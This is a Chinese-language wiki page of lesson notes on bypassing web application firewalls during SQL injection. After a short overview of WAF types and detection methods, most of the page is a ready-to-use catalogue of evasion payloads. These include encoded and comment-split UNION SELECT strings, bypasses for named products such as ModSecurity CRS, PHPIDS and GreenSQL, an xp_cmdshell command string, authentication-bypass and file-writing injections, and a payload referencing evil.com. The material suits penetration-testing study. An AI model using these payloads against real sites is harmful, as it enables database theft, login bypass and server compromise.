Welcome to the mexine wiki!
# 课时1：SQL注入中的WAF绕过
# WAF的划分
## 云WAF
阿里云云盾 
加速乐 
百度云加速
## 主机防护软件
云锁 
安全狗
## 硬件IPS/IDS以及软硬件WAF
绿盟WAF
imperva
safeline

# WAF全称：web application Firewalls
审计设备：用来截获所有的HTTP数据或者仅仅满足某些规则的会话
访问控制设备：用来控制web应用的访问，既包括主动安全模式也包括被动安全模式
结构、网络设计工具：当运行工具在反向代理模式，他们被用来分配职能集中控制虚拟基础架构等
web应用加固工具：增强被保护web应用的安全性，它不仅仅能够屏蔽web应用固有的弱点而且能保护web应用编辑错误导致的安全隐患。
# WAF弱点
仍然能够绕过
可能误报
影响性能
# WAF识别外部攻击的方式
1.通过扫描器指纹（head字段、请求参数值）会有明显的标识出现
2.单IP+COOKIE某时间段内触发规则的次数
3.隐藏的连接标签等（<a>类似蜜罐）
4.cookie植入
5.验证码验证，扫描器无法自动填充验证码
6.单IP请求时间段内webservice返回HTTP状态404比例，扫描器基于字典进行敏感目录或文件扫描，文件找不到的时候返回404
# WAF常见特点
异常检测协议拒绝不符合HTTP标准的请求
增强的输入验证代理和服务器端的验证而不只是限于客户端验证
白名单&黑名单，白名单适用于稳定的web应用，黑名单适用于处理已知问题
基于规则和基于异常的保护，基于规则更多依赖黑名单机制，基于异常更加灵活
# WAF绕过技巧
## 大小写混合
使用场景：只针对大写或者小写的关键字匹配技术；正则表达式未使用/i参数，/express/i匹配时大小写不敏感便无法绕过。
Exmaple：
	/index.php?page_id=-15 uNIoN sELect 1,2,3,4
## 替换关键字
适用场景：
正则表达式仅替换或删除一次select、union等关键字
Exmaple：
	/index.php?page_id=-15 UNIunionON SELselectECT 1,2,3,4

## URL编码
Example：
	/index.php?id=1%252f%252a*/UNION%252f%252a/SELECT

## 十六进制编码
Example：
	/index.php?page_id=-15/*!u%6eion*//*!se%6cect*/1,2,3,4,
	SELECT(extractvalue(0x3C613E61646D696E3C2F613E,0x2f61))
注: 前面%6e是对单个字符进行编码, 后面0x3C613E61646D696E3C2F613E是对字符串进行编码
## 使用Unicode编码
单引号：%u0027、%u02b9、%u02bc、%u02c8、%u2032、%uff07、%c0%27、%c0%a7、%e0%80%a7
空格：%u0020、%uff00、%c0%20、%c0%a0、%e0%80%a0
左括号：%u0028、%uff08、%c0%28、%c0%a8、%e0%80%a8
右括号：%u0029、%uff09、%c0%29、%c0%a9、%e0%80%a9
Example：
	?id=10%D6'%20AND%201=2%23
	双字节绕过: 比如'转译变为\', \的十六进制为%5C, 因此变为%D6%5C', %D6%5C构成一个双字节(unicode字节), 从而单引号可以正常使用
Example：SELECT 'Ä'='A'; #1
	采用不同编码的字符进行比较, 比较结果可能为True或False, Unicode编码种类繁多, 基于黑名单的过滤器无法处理, 从而绕过

## 使用注释符
常见注释符
#
--
-- -
--+
Example：
 /index.php?page_id=-15 %55nION/**/%53ElecT 1,2,3,4 'union%a0select pass from users#
/**/用于规避对空格的依赖或关键词的识别
#、--+ 用于终结查询语句
## 内联注释
/!content/只有Mysql才会正常识别content的内容
Example：
 /index.php?page_id=-15/*!UNION*//*!SELECT*/1,2,3

/index.php?page_id=null%0A/**//*!50000%55nIOn*//*yoyu*/all/**/%0A
/*!%53eLEct*/%0A/*nnaa*/+1,2,3,4…

注：前者使用内联注释, 后者使用內联+普通注释

## 函数或变量
hex()、bin() ==> ascii() 
sleep() ==>benchmark()
concat_ws()==>group_concat()
mid()、substr() ==> substring()
@@user ==> user()
@@datadir ==> datadir()

Example：
无法使用substring()和substr()时：
 	?id=1+and+ascii(lower(mid((select+pwd+from+users+limit+1,1),1,1)))=74
或者
	substr((select 'password'),1,1) = 0x70
	strcmp(left('password',1), 0x69) = 1
	strcmp(left('password',1), 0x70) = 0
	strcmp(left('password',1), 0x71) = -1
# 等价函数和命令
### 符号
and ==> &&、or ==> ||
= ==> <、>、like
### 空白字符 =>
SQLLite: 0A, 0D, 0C, 09, 20
MySQL5: 09, 0A, 0B, 0C, 0D, A0, 20
PostgreSQL: 0A, 0D, 0C, 09, 20
Oracle 11g: 00, 0A, 0D, 0C, 09, 20
MSSQL: 01, 02, 03, 04, 05, 06, 07, 08, 09, 0A, 0B, 0C, 0D, 0E, 0F, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 1A, 1B, 1C, 1D, 1E, 1F, 20

### 生僻函数
Select UpdateXML('<script x=_></script> ','/script/@x/','src=//evil.com'); 
?id=1 and 1=(updatexml(1,concat(0x3a,(select user())),1))
SELECT xmlelement(name img,xmlattributes(1as src,'a\l\x65rt(1)'as \117n\x65rror));　//postgresql
?id=1 and extractvalue(1, concat(0x5c, (select table_name from information_schema.tables limit 1)));

### 使用特殊符号

使用反引号`，例如select `version()`，可以用来过空格和正则，特殊情况下还可以将其做注释符用 
神奇的"-+."，select+id-1+1.from users; "+"是用于字符串连接的，"-"和"."在此也用于连接，可以逃过空格和关键字过滤 
@符号，select@\^1.from users; @用于变量定义如@var_name，一个@表示用户定义，@@表示系统变量
Mysql function() as xxx 也可不用as和空格
select-count(id)test from users; //绕过空格限制
可能发挥大作用的字符：`、~、!、@、%、()、[]、.、-、+ 、|、%00
Example：
用于关键词拆分：
'se'+'lec'+'t’
%S%E%L%E%C%T 1
1.aspx?id=1;EXEC('ma'+'ster..x'+'p_cm'+'dsh'+'ell "net user"')
id=1+(UnI)(oN)+(SeL)(EcT)
Access中"[]"用于表和列, "()"用于数值, 也可作为分隔
操作符：> > ，<<，>=，<=，<>，<=>，XOR，DIV，SOUNDS LIKE，RLIKE，REGEXP，IS，NOT，BETWEEN
## HTTP参数控制
HPC(HTTP Parameter Contamination)
	RFC2396定义了一些字符：
Unreserved(未保留): a-z, A-Z, 0-9 and _ . ! ~ * ' ()
Reserved(保留): ; / ? : @ & = + $ ,
Unwise(欠考虑): { } | \ ^ [ ] `
不同的Web服务器处理特殊请求时的不同处理：
# 缓冲区溢出
缓冲区溢出用于对付WAF在内的软件本身, 不少WAF是由C语言编写而成, C语言自身没有缓冲区溢出保护机制, 因此如果WAF在处理测试向量时超出了其缓冲区长度将引发bug的产生, 从而绕过WAF	
Example：
	?id=1 and (select 1)=(Select 0xA*1000)+UnIoN+SeLeCT+1,2,version(),4,5,database()
,user(),8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,2
其中：A*1000为1000个A
# 将上述的绕过技巧进行整合
Example：
	index.php?page_id=-15+and+(select 1)=(Select 0xAA[..(add about 1000 "A")..])+
/*!uNIOn*/+/*!SeLECt*/+1,2,3,4…
	id=1/*!UnIoN*/+SeLeCT+1,2,concat(/*!table_name*/)+FrOM /*information_schema*/
.tables /*!WHERE */+/*!TaBlE_ScHeMa*/+like+database()– -
	?id=-725+/*!UNION*/+/*!SELECT*/+1,GrOUp_COnCaT(COLUMN_NAME),3,4,5
+FROM+/*!INFORMATION_SCHEM*/.COLUMNS+WHERE+TABLE_NAME=0x41646d696e--
# SQL Filter的实现及Evalion(逃避)
SQL注入使用最多的关键字
	and, or, union, where, limit, group by, select, ', hex, substr, white space
检测它们的完整正则表达式
	preg_match('/(and|or|union|where|limit|group by|select|\'|hex|substr|\s)/i', $id)
模糊及绕过技巧
通过conv(10-36], 10, 36)可以实
现所有字符的表示
使用数学函数
# Sqlmap下的Bypass Waf Tamper
base64encode.py
    对payload使用Base64编码
between.py
    分别用"NOT BETWEEN 0 AND #"替换大于号">"，"BETWEEN # AND #"替换等于号"="
bluecoat.py
    在SQL语句之后用有效的随机空白符替换空格符，随后用"LIKE"替换等于号"="
chardoubleencode.py
    对给定的payload全部字符使用双重URL编码（不处理已经编码的字符
halfversionedmorekeywords.py
    在每个关键字之前添加MySQL注释
randomcomments.py
    向SQL关键字中插入随机注释
space2comment.py
	用"/**/"替换空格符
space2mysqlblank.py
	用一组有效的备选字符集当中的随机空白符替换空格符
space2plus.py
	用加号"+"替换空格符




e107 CMS






Bypass (大小写变换+URL编码)
	vuln.php/trackback?inject=UNI%6fN SELECT





PHP-Nuke CMS






Bypass  (空白符+URL编码+大小写)
	vuln.php?inject=%a0UNI%6fN(SELECT'ad_click'




TYPO3 CMS
	$val = str_replace(array("'"," ","("),"",$arrFields[$fname]); // basic defence


Bypass(反引号代替空格)
	vuln.php?id=1/**/union%a0select/**/1,pass,3`a`from`users`







ModSecurity CRS 2.0.9 
1'and 0x61=(/*foo*/SELECT mid(pass,1,1) from users limit 1,1)and'1 
1'union/*!select*/pass,load_file(0x123456789)from users-- -
PHPIDS 0.6.4 
foo'!=@a:=0x1 div'1a false != true 　　//auth bypassfoo'div 
count(select`pass`from(users)where mid(pass,1,1)rlike lower(conv(10,pi()*pi(),pi()*pi())) )-'0
a'in(true) and false */*!(true)union#newline select pass`alias`from users where true*/* n'1





GreenSQL 1.3.0 
检测关键字：
	union, information_schema, into outfile, current_user, current_date, version 
检测函数：
	mid(), substring(), substr(), load_file(), benchmark(), user(), database(), version()
admin' or 1='1 // auth bypass
'-(1)union(select table_name,load_file('/tmp/test'),@@version
from /*! information_schema.tables */);%00 //select union
'-'' into%a0outfile '/tmp/test //write to file



测试过程中，可以使用SQLi Cheet sheet提供的测试语句，能提供测试方向

All DB https://www.netsparker.com/blog/web-security/sql-injection-cheat-sheet/

MSSQL  http://pentestmonkey.net/cheat-sheet/sql-injection/mssql-sql-injection-cheat-sheet

Oracle http://pentestmonkey.net/cheat-sheet/sql-injection/oracle-sql-injection-cheat-sheet

MySQL http://pentestmonkey.net/cheat-sheet/sql-injection/mysql-sql-injection-cheat-sheet

# SQLi Filter Evasion Cheat sheet
注释 
' or 1=1# 
' or 1=1/* (MySQL < 5.1) 
' or 1=1;%00 
' or 1=1 union select 1,2 as ` 
' or#newline 
' /*!50000or*/1='1 
' /*!or*/1='1

前缀 
+ – ~ !
' or –+2=- -!!!'2
操作符
^, =, !=, %, /, *, &, &&, |, ||, , >>, <=, <=, ,, XOR, DIV, LIKE, SOUNDS LIKE, RLIKE, REGEXP, LEAST, GREATEST, CAST, CONVERT, IS, IN, NOT, MATCH, AND, OR, BINARY, BETWEEN, ISNULL 


空格
%20 %09 %0a %0b %0c %0d %a0 /**/
'or+(1)sounds/**/like"1"–%a0-
'union(select(1),tabe_name,(3)from`information_schema`.`tables`)#
有引号的字符串
SELECT 'a' 
SELECT "a" 
SELECT n'a' 
SELECT b'1100001'
SELECT _binary'1100001
'SELECT x'61'






没有引号的字符串
'abc' = 0×616263　　
' and substr(data,1,1) = 'a'#　　
' and substr(data,1,1) = 0x61 # 0x6162　　
' and substr(data,1,1) = unhex(61)    # unhex(6162)　　
' and substr(data,1,1) = char(97  )# char(97,98)　　
' and substr(data,1,1) = 'a'#　　
' and hex(substr(data,1,1)) = 61#　　
' and ascii(substr(data,1,1)) = 97#　　
' and ord(substr(data,1,1)) = 97# 　　
' and substr(data,1,1) = lower(conv(10,10,36))# 'a'


别名
select pass as alias from users 
select pass`alias alias`from users
字型
' or true = '1 # or 1=1
' or round(pi(),1)+true+true = version() # or 3.1+1+1 = 5.1
' or '1 # or true
操作符字型
select * from users where 'a'='b'='c’
select * from users where ('a'='b')='c’
select * from users where (false)='c'




认证绕过'=' 
select * from users where name = "="
select * from users where false = "
select * from users where 0 = 0
select * from users where true#函数过滤器ascii (97)
load_file/*foo*/(0×616263)
用函数构建字符串
'abc' = unhex(616263)
'abc' = char(97,98,99)
hex('a') = 61
ascii('a') = 97


ord('a') = 97
'ABC' = concat(conv(10,10,36),conv(11,10,36),conv(12,10,36))

提取字符串
substr('abc',1,1) = 'a’
substr('abc' from 1 for 1) = 'a’
substring('abc',1,1) = 'a’
substring('abc' from 1 for 1) = 'a’
mid('abc',1,1) = 'a’
mid('abc' from 1 for 1) = 'a’

insert(insert('abc',1,0,space(0)),2,222,space(0)) = 'a' 
space(0) = trim(version()from(version()))
lpad('abc',1,space(1)) = 'a’
rpad('abc',1,space(1)) = 'a’
left('abc',1) = 'a’
reverse(right(reverse('abc'),1)) = 'a'
搜索字符串
locate('a','abc')
position('a','abc’)
position('a' IN 'abc')
instr('abc','a')
substring_index('ab','b',1)
分割字符串
length(trim(leading 'a' FROM 'abc'))
length(replace('abc', 'a', ")) 
比较字符串
strcmp('a','a') 
mod('a','a') 
find_in_set('a','a')
field('a','a')
count(concat('a','a'))
字符串长度
length() 
bit_length() 
char_length()

关键字过滤
Connected keyword filtering
(0)union(select(table_name),column_name,…
0/**/union/*!50000select*/table_name`foo`/**/…
0%a0union%a0select%09group_concat(table_name)… .
0'union all select all`table_name`foo from`information_schema`. `tables`
控制流
case 'a' when 'a' then 1 [else 0] end
case when 'a'='a' then 1 [else 0] end
if('a'='a',1,0)
ifnull(nullif('a','a'),1)

# 二阶SQL注入

一阶SQL注入事件时序：
攻击者在HTTP请求中提交某种经过构思的输入
应用处理输入，导致攻击者注入的SQL查询被执行
如果可行的话，会在应用对请求的响应中向攻击者返回查询结果
二阶SQL注入事件时序：
攻击者在HTTP请求中提交某种经过构思的输入
应用程序存储该输入(通常保存在数据库中)以便后面使用并响应请求
攻击者提交第二个(不同的)请求
为处理第二个请求，应用会检索已经存储的输入并处理它，从而导致攻击者注入的SQL查询被执行
如果可行的话，会在应用对第二个请求的响应中向攻击者返回查询结果
案例：百度某系统SQL注入到Getshell
http://wooyun.jozxing.cc/static/bugs/wooyun-2015-0157024.html
作者通过构造二次注入来写webshell







